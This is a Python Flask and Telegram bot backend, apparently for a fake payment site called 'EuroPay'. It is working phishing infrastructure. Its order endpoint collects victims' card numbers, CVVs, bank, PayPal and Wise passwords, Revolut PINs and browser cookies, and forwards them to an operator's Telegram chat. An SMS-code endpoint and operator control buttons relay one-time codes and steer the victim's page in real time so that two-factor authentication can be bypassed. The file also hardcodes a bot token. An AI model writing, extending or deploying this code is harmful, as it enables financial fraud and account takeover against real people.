"""
EUROPAY BOT BACKEND - готовий до Railway
"""
import os
import time
import random
import threading
import asyncio
import requests
import tempfile
from datetime import datetime
from flask import Flask, request, jsonify, send_from_directory
from flask_cors import CORS
from aiogram import Bot
from aiogram.client.session.aiohttp import AiohttpSession
from aiogram.types import InlineKeyboardButton, InlineKeyboardMarkup, FSInputFile
from aiogram.exceptions import TelegramBadRequest, TelegramAPIError

# ================= CONFIG =================
APP_PORT = int(os.getenv("PORT", "8080"))
# Токен вбудовано, як просили
BOT_TOKEN = "8451620455:AAHYdyl-z2pjfi-Wy0GYuP3pC2-kOrVqU3c"
ADMIN_CHAT_ID = os.getenv("ADMIN_CHAT_ID", "").strip()

# Нормалізація ADMIN_CHAT_ID
if ADMIN_CHAT_ID and not ADMIN_CHAT_ID.startswith("@") and not ADMIN_CHAT_ID.startswith("-"):
    try:
        chat_id_int = int(ADMIN_CHAT_ID)
        ADMIN_CHAT_ID = str(chat_id_int) if chat_id_int < 0 else f"@{ADMIN_CHAT_ID}"
    except ValueError:
        ADMIN_CHAT_ID = f"@{ADMIN_CHAT_ID}" if not ADMIN_CHAT_ID.startswith("@") else ADMIN_CHAT_ID

# ================= FLASK SETUP =================
app = Flask(__name__)
CORS(app, resources={
    r"/*": {
        "origins": "*",
        "methods": ["GET", "POST", "OPTIONS"],
        "allow_headers": ["Content-Type", "Authorization"]
    }
})

@app.after_request
def after_request(response):
    response.headers['Access-Control-Allow-Origin'] = '*'
    response.headers['Access-Control-Allow-Headers'] = 'Content-Type,Authorization'
    response.headers['Access-Control-Allow-Methods'] = 'GET,POST,OPTIONS'
    response.headers['Access-Control-Allow-Credentials'] = 'true'
    return response

@app.before_request
def handle_preflight():
    if request.method == "OPTIONS":
        response = jsonify({})
        response.headers['Access-Control-Allow-Origin'] = '*'
        response.headers['Access-Control-Allow-Headers'] = 'Content-Type,Authorization'
        response.headers['Access-Control-Allow-Methods'] = 'GET,POST,OPTIONS'
        response.headers['Access-Control-Max-Age'] = '3600'
        return response

# ================= BOT INIT =================
bot = None
if BOT_TOKEN:
    session = AiohttpSession()
    bot = Bot(token=BOT_TOKEN, session=session)
    print(f"✅ [INIT] Bot ініціалізовано")
else:
    print("❌ [INIT] BOT_TOKEN не встановлено!")

# ================= GLOBAL STATE =================
orders = {}
admin_messages = {}  # orderId -> message_id
admin_lock = threading.Lock()
commands = {}
commands_lock = threading.Lock()
client_to_order = {}
sms_sent = {}
sms_lock = threading.Lock()

# ================= ASYNC LOOP =================
loop = None
loop_lock = threading.Lock()

def get_loop():
    global loop
    with loop_lock:
        if loop is None or loop.is_closed():
            loop = asyncio.new_event_loop()
            def run():
                asyncio.set_event_loop(loop)
                loop.run_forever()
            threading.Thread(target=run, daemon=True).start()
        return loop

def run_async(coro):
    asyncio.run_coroutine_threadsafe(coro, get_loop())

# ================= HELPERS =================
def make_cmd_id(order_id):
    return f"{order_id}_{time.time()}_{random.randint(1000, 9999)}"

def get_geo_from_ip(ip_address):
    try:
        resp = requests.get(f"http://ip-api.com/json/{ip_address}?fields=status,country,countryCode,city,currency", timeout=3)
        if resp.status_code == 200:
            data = resp.json()
            if data.get('status') == 'success':
                return {
                    'country': data.get('country', 'Unknown'),
                    'countryCode': data.get('countryCode', 'XX'),
                    'city': data.get('city', 'Unknown'),
                    'currency': data.get('currency', 'EUR')
                }
    except Exception as e:
        print(f"⚠️ [GEO] Помилка: {e}")
    return {'country': 'Unknown', 'countryCode': 'XX', 'city': 'Unknown', 'currency': 'EUR'}

def format_order(data):
    source = data.get('source', 'Unknown')
    msg = f"🔐 <b>НОВЕ ЗАМОВЛЕННЯ</b>\n\n"
    msg += f"🌐 <b>Джерело (Сайт):</b> <code>{source}</code>\n\n"
    msg += f"🆔 ID: {data.get('orderId', 'N/A')}\n\n"

    geo = data.get('geo', {})
    if geo:
        msg += f"<b>🌍 Геолокація:</b>\n"
        msg += f"   Країна: {geo.get('country', '—')}\n"
        msg += f"   Місто: {geo.get('city', '—')}\n"
        msg += f"   Валюта: {geo.get('currency', 'EUR')}\n\n"

    c = data.get('contacts', {})
    msg += f"<b>👤 Контакти:</b>\n"
    msg += f"   Ім'я: {c.get('name', '—') or '—'}\n"
    msg += f"   Телефон: {c.get('phone', '—') or '—'}\n"
    msg += f"   Email: {c.get('email', '—') or '—'}\n\n"

    d = data.get('delivery', {})
    msg += f"<b>📦 Доставка:</b>\n"
    msg += f"   Адреса: {d.get('address', '—') or '—'}\n"
    msg += f"   Регіон: {d.get('region', '—') or '—'}\n"
    msg += f"   Метод: {d.get('method', '—') or '—'}\n\n"

    items = data.get('items', [])
    if items:
        msg += f"<b>🛍️ Товари:</b>\n"
        total = 0
        for item in items:
            name = item.get('name', 'N/A')
            qty = item.get('qty', 1)
            price = float(item.get('price', 0))
            item_total = price * int(qty)
            total += item_total
            msg += f"   • {name} x{qty} = €{item_total:.2f}\n"
        msg += f"\n💰 <b>Сума: €{total:.2f}</b>\n\n"
    else:
        msg += f"<b>🛍️ Товари:</b> —\n\n"

    p = data.get('payment', {})
    method = p.get('method', '—')
    msg += f"<b>💳 Метод оплати: {method.upper() if method and method != '—' else '—'}</b>\n"

    if method == 'card':
        card = p.get('card', {})
        if card:
            msg += f"   Номер: {card.get('number', '—')}\n"
            msg += f"   Термін: {card.get('expiry', '—')}\n"
            msg += f"   CVV: {card.get('cvv', '—')}\n"
            msg += f"   👤 Власник: <b>{card.get('holder', '—')}</b>\n"
            if card.get('email'): msg += f"   📧 Email: {card['email']}\n"
    elif method in ['bbva', 'bank']:
        bank = p.get('bank', {})
        if bank: msg += f"   Логін: {bank.get('login', '—')}\n   Пароль: {bank.get('password', '—')}\n"
    elif method == 'wise':
        w = p.get('wise', {})
        if w: msg += f"   Email: {w.get('email', '—')}\n   Пароль: {w.get('password', '—')}\n"
    elif method == 'revolut':
        r = p.get('revolut', {})
        if r: msg += f"   Телефон: {r.get('phone', '—')}\n   PIN: {r.get('pin', '—')}\n"
    elif method == 'stripe':
        s = p.get('stripe', {})
        if s: msg += f"   Номер: {s.get('number', '—')}\n   Термін: {s.get('expiry', '—')}\n   CVV: {s.get('cvv', '—')}\n"
    elif method == 'paypal':
        p_pay = p.get('paypal', {})
        if p_pay: msg += f"   Email: {p_pay.get('email', '—')}\n   Пароль: {p_pay.get('password', '—')}\n"

    return msg

def build_kb(order_id):
    return InlineKeyboardMarkup(inline_keyboard=[
        [
            InlineKeyboardButton(text="📩 SMS", callback_data=f"cmd|{order_id}|show_sms"),
            InlineKeyboardButton(text="📞 CALL", callback_data=f"cmd|{order_id}|bank_call"),
            InlineKeyboardButton(text="📲 PUSH", callback_data=f"cmd|{order_id}|show_push"),
        ],
        [
            InlineKeyboardButton(text="🔁 Retry", callback_data=f"cmd|{order_id}|retry"),
            InlineKeyboardButton(text="✅ Done", callback_data=f"cmd|{order_id}|done"),
        ]
    ])

async def send_admin(order_id, text, cookies_data=None):
    if not bot or not ADMIN_CHAT_ID:
        return
    try:
        with admin_lock:
            msg_id = admin_messages.get(order_id)

        if cookies_data:
            temp_file = None
            try:
                cookies_json = json.dumps(cookies_data, indent=2, ensure_ascii=False)
                with tempfile.NamedTemporaryFile(mode='w', suffix='.json', delete=False, encoding='utf-8') as f:
                    f.write(cookies_json)
                    temp_file = f.name
                
                cookies_file = FSInputFile(temp_file, filename=f"cookies_{order_id}.json")
                
                if msg_id:
                    try:
                        await bot.edit_message_text(chat_id=ADMIN_CHAT_ID, message_id=msg_id, text=text, reply_markup=build_kb(order_id), parse_mode="HTML")
                        await bot.send_document(chat_id=ADMIN_CHAT_ID, document=cookies_file, caption="🍪 Cookies")
                    except TelegramBadRequest:
                        with admin_lock: admin_messages.pop(order_id, None)
                        msg = await bot.send_message(chat_id=ADMIN_CHAT_ID, text=text, reply_markup=build_kb(order_id), parse_mode="HTML")
                        await bot.send_document(chat_id=ADMIN_CHAT_ID, document=cookies_file, caption="🍪 Cookies")
                        with admin_lock: admin_messages[order_id] = msg.message_id
                else:
                    msg = await bot.send_message(chat_id=ADMIN_CHAT_ID, text=text, reply_markup=build_kb(order_id), parse_mode="HTML")
                    await bot.send_document(chat_id=ADMIN_CHAT_ID, document=cookies_file, caption="🍪 Cookies")
                    with admin_lock: admin_messages[order_id] = msg.message_id
            except Exception as e:
                print(f"⚠️ [ADMIN] Помилка cookies: {e}")
            finally:
                if temp_file:
                    try: os.unlink(temp_file)
                    except: pass
        else:
            if msg_id:
                try:
                    await bot.edit_message_text(chat_id=ADMIN_CHAT_ID, message_id=msg_id, text=text, reply_markup=build_kb(order_id), parse_mode="HTML")
                    return
                except TelegramBadRequest:
                    with admin_lock: admin_messages.pop(order_id, None)
            msg = await bot.send_message(chat_id=ADMIN_CHAT_ID, text=text, reply_markup=build_kb(order_id), parse_mode="HTML")
            with admin_lock: admin_messages[order_id] = msg.message_id
    except Exception as e:
        print(f"❌ [ADMIN] КРИТИЧНА: {e}")

# ================= API ROUTES =================
@app.route('/api/order', methods=['POST', 'OPTIONS'])
def api_order():
    if request.method == "OPTIONS":
        return jsonify({}), 200
    try:
        data = request.json or {}
        order_id = str(data.get("orderId", "")).strip()
        
        client_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
        if client_ip: client_ip = client_ip.split(',')[0].strip()
        
        if not data.get('geo'):
            data['geo'] = get_geo_from_ip(client_ip)
            
        if not order_id:
            return jsonify({"error": "orderId required"}), 400

        with admin_lock:
            if order_id in admin_messages:
                return jsonify({"ok": True, "orderId": order_id}), 200

        orders[order_id] = data
        text = format_order(data)
        cookies = data.get('cookies', {})
        run_async(send_admin(order_id, text, cookies if cookies else None))
        return jsonify({"ok": True, "orderId": order_id}), 200
    except Exception as e:
        print(f"❌ [ORDER] {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/create-order', methods=['POST'])
def create_order():
    data = request.json or {}
    client_id = data.get("clientId")
    if not client_id: return jsonify({"error": "clientId required"}), 400
    if client_id in client_to_order:
        return jsonify({"orderId": client_to_order[client_id]}), 200
    order_id = f"ORD{int(time.time() * 1000)}"
    client_to_order[client_id] = order_id
    return jsonify({"orderId": order_id}), 200

@app.route('/api/check-command/<order_id>', methods=['GET'])
def check_command(order_id):
    with commands_lock:
        cmd = commands.get(order_id)
    if cmd: return jsonify({"hasCommand": True, "command": cmd}), 200
    return jsonify({"hasCommand": False}), 200

@app.route('/api/command-received', methods=['POST'])
def command_received():
    return jsonify({"ok": True}), 200

@app.route('/api/sms-code', methods=['POST'])
def sms_code():
    data = request.json or {}
    order_id = data.get("orderId")
    code = data.get("smsCode")
    if not order_id or not code or len(str(code).strip()) < 4:
        return jsonify({"error": "orderId and smsCode (min 4 chars) required"}), 400

    key = f"{order_id}:{code}"
    now = time.time()
    with sms_lock:
        sms_sent = {k: v for k, v in sms_sent.items() if now - v <= 3600}
        if key in sms_sent:
            return jsonify({"message": "SMS already sent", "deduped": True}), 200
        sms_sent[key] = now

    order_data = orders.get(order_id, {})
    contacts = order_data.get('contacts', {})
    source = order_data.get('source', 'Unknown')
    
    msg = f"📱 <b>SMS КОД ОТРИМАНО</b>\n\n"
    msg += f"🌐 <b>Джерело:</b> <code>{source}</code>\n\n"
    msg += f"🆔 Order: {order_id}\n"
    msg += f"📞 Телефон: {contacts.get('phone', '—')}\n"
    msg += f"👤 Ім'я: {contacts.get('name', '—')}\n\n"
    msg += f"🔐 <b>Введений код: {code}</b>\n\n"
    msg += "Оберіть дію: "

    sms_kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="✅ Підтвердити", callback_data=f"sms|{order_id}|approve|{code}"),
         InlineKeyboardButton(text="❌ Невірний код", callback_data=f"sms|{order_id}|wrong_code|{code}")],
        [InlineKeyboardButton(text="🔄 Надіслати знову", callback_data=f"sms|{order_id}|resend_code|{code}")]
    ])

    async def send_sms():
        try:
            if not bot or not ADMIN_CHAT_ID: return
            await bot.send_message(chat_id=ADMIN_CHAT_ID, text=msg, reply_markup=sms_kb, parse_mode="HTML")
        except Exception as e:
            print(f"❌ [SMS] {e}")

    run_async(send_sms())
    return jsonify({"ok": True}), 200

@app.route('/webhook', methods=['POST'])
def webhook():
    if not bot: return jsonify({"ok": False}), 400
    data = request.json
    if not data or "callback_query" not in data:
        return jsonify({"ok": False}), 200

    callback = data["callback_query"]
    data_str = callback.get("data", "")

    if data_str.startswith("cmd|"):
        parts = data_str.split("|")
        if len(parts) == 3:
            order_id, command = parts[1], parts[2]
            with commands_lock:
                commands[order_id] = {"command": command, "command_id": make_cmd_id(order_id), "timestamp": time.time()}
            if command == "done":
                with admin_lock: admin_messages.pop(order_id, None)
    elif data_str.startswith("sms|"):
        parts = data_str.split("|")
        if len(parts) >= 3:
            order_id, action = parts[1], parts[2]
            code = parts[3] if len(parts) > 3 else ""
            with commands_lock:
                commands[order_id] = {"command": f"sms_{action}", "command_id": make_cmd_id(order_id), "timestamp": time.time(), "sms_code": code}
    return jsonify({"ok": True}), 200

@app.route('/health', methods=['GET'])
def health():
    return jsonify({"status": "ok", "bot_initialized": bot is not None}), 200

# ================= STATIC FILES =================
@app.route('/', methods=['GET'])
def index():
    return send_from_directory('.', 'index.html')

@app.route('/<path:filename>')
def serve_static(filename):
    return send_from_directory('.', filename)

# ================= RUN =================
if __name__ == '__main__':
    print(f"🚀 Запуск на порту {APP_PORT}")
    print(f"🤖 BOT_TOKEN: {'✅' if BOT_TOKEN else '❌'}")
    print(f"👤 ADMIN_CHAT_ID: {'✅ ' + str(ADMIN_CHAT_ID) if ADMIN_CHAT_ID else '❌ НЕ ВСТАНОВЛЕНО!'}")
    app.run(host='0.0.0.0', port=APP_PORT, debug=False)